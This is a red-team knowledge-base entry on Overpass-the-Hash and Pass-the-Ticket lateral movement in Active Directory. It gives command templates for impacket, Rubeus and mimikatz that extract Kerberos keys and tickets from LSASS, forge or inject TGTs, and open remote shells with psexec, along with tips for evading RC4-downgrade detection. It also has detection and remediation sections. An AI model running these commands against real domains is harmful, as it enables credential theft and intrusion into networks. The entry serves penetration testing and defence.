---
id: LM-OVERPASS-PTT
title: "Overpass-the-Hash / Pass-the-Ticket"
category: lateral-movement
attack: ["T1550.003", "T1558", "T1550.002"]
platforms: ["windows", "ad"]
tags: ["kerberos", "pass-the-ticket", "overpass-the-hash", "rubeus", "impacket"]
tools: ["impacket", "rubeus", "mimikatz", "netexec"]
risk: medium
---
# Overpass-the-Hash / Pass-the-Ticket

> **ATT&CK:** T1550.003, T1558, T1550.002 · **Category:** Lateral Movement · **Platforms:** windows, ad · **OPSEC risk:** medium

## Overview

Overpass-the-Hash (aka Pass-the-Key) converts a captured NT hash or AES key into a full Kerberos TGT, letting you authenticate with tickets instead of NTLM; Pass-the-Ticket reuses a stolen/forged TGT or TGS (.kirbi/ccache) directly. Unlike Pass-the-Hash (LM-PASS-THE-HASH), which forces NTLM, this keeps you on Kerberos so lateral movement blends with normal domain traffic. On an engagement you use it after harvesting hashes/keys or extracting live tickets from LSASS to move to hosts the account can reach. Requesting the TGT with an AES key avoids the RC4 downgrade signal that an NT hash produces.

## Commands

```bash
# Overpass-the-Hash: turn an NT hash into a Kerberos TGT and save it as <USER>.ccache.
impacket-getTGT <DOMAIN>/<USER> -hashes :<HASH>
# Pass-the-Key variant using an AES256 key; avoids the RC4-HMAC (etype 0x17) downgrade tell seen with NT hashes.
impacket-getTGT <DOMAIN>/<USER> -aesKey <AES256KEY>
# Point Kerberos tooling at the ccache and move laterally with the ticket; no password or hash crosses the wire.
export KRB5CCNAME=<USER>.ccache && impacket-psexec -k -no-pass <DOMAIN>/<USER>@<TARGET>
# Windows/Rubeus overpass-the-hash: request a TGT from the NT hash and inject it into the current logon session (use /aes256:<KEY> to stay quiet).
Rubeus.exe asktgt /user:<USER> /domain:<DOMAIN> /rc4:<HASH> /ptt
# Extract Kerberos long-term keys (RC4/AES) and ticket material from LSASS on a compromised host (requires local admin/SYSTEM; touches lsass).
mimikatz # sekurlsa::ekeys
# Pass-the-Ticket: inject a harvested TGT/TGS into the current session for onward authentication.
mimikatz # kerberos::ptt <TICKET>.kirbi
# Dump all cached tickets as base64 for triage/reuse on another host.
Rubeus.exe dump /nowrap
```

## Detection & OPSEC

Overpass-the-Hash with an NT hash requests a TGT with RC4-HMAC encryption, producing DC Event 4768 (TGT request) with Ticket Encryption Type 0x17 where AES (0x12) is the norm — a classic encryption-downgrade signal; requesting with an AES key (Pass-the-Key) suppresses it. Pass-the-Ticket injection (mimikatz/Rubeus ptt) places a ticket into memory without a corresponding AS-REQ, so a TGS use (4769) or target network logon (4624 type 3) with no preceding 4768 from that host/IP is a high-fidelity tell; tickets used from an IP different from where they were issued, or outliving the logon session, are also distinctive. Credential/ticket extraction via sekurlsa::ekeys opens a handle to lsass.exe (Security 4656/Sysmon 10) and is heavily flagged by EDR. klist on the host reveals injected tickets. Overall moderate: AES tickets blend well, but ticket/logon-event correlation in a SIEM reliably surfaces it.

## Remediation

Enforce AES-only Kerberos and alert on 4768/4769 events using RC4-HMAC (etype 0x17) as a downgrade indicator. Add privileged accounts to the Protected Users group (forces AES, blocks NTLM/RC4, prevents caching of long-term keys and delegation) and enable Credential Guard to stop LSASS key/ticket extraction. Shorten Kerberos TGT/TGS lifetimes, disable DES/RC4, and reset the krbtgt account twice (periodically) to invalidate forged tickets. In the SIEM, alert on TGS usage (4769) without a preceding AS-REQ (4768) from the same host, tickets used from unexpected source IPs, and handle access to lsass. Pair with LAPS, a tiered-admin model, and 'Deny log on' GPOs so Tier-0 credentials never touch workstations.

## References

- https://attack.mitre.org/techniques/T1550/003/
- https://attack.mitre.org/techniques/T1558/
- https://www.thehacker.recipes/ad/movement/kerberos/pass-the-ticket

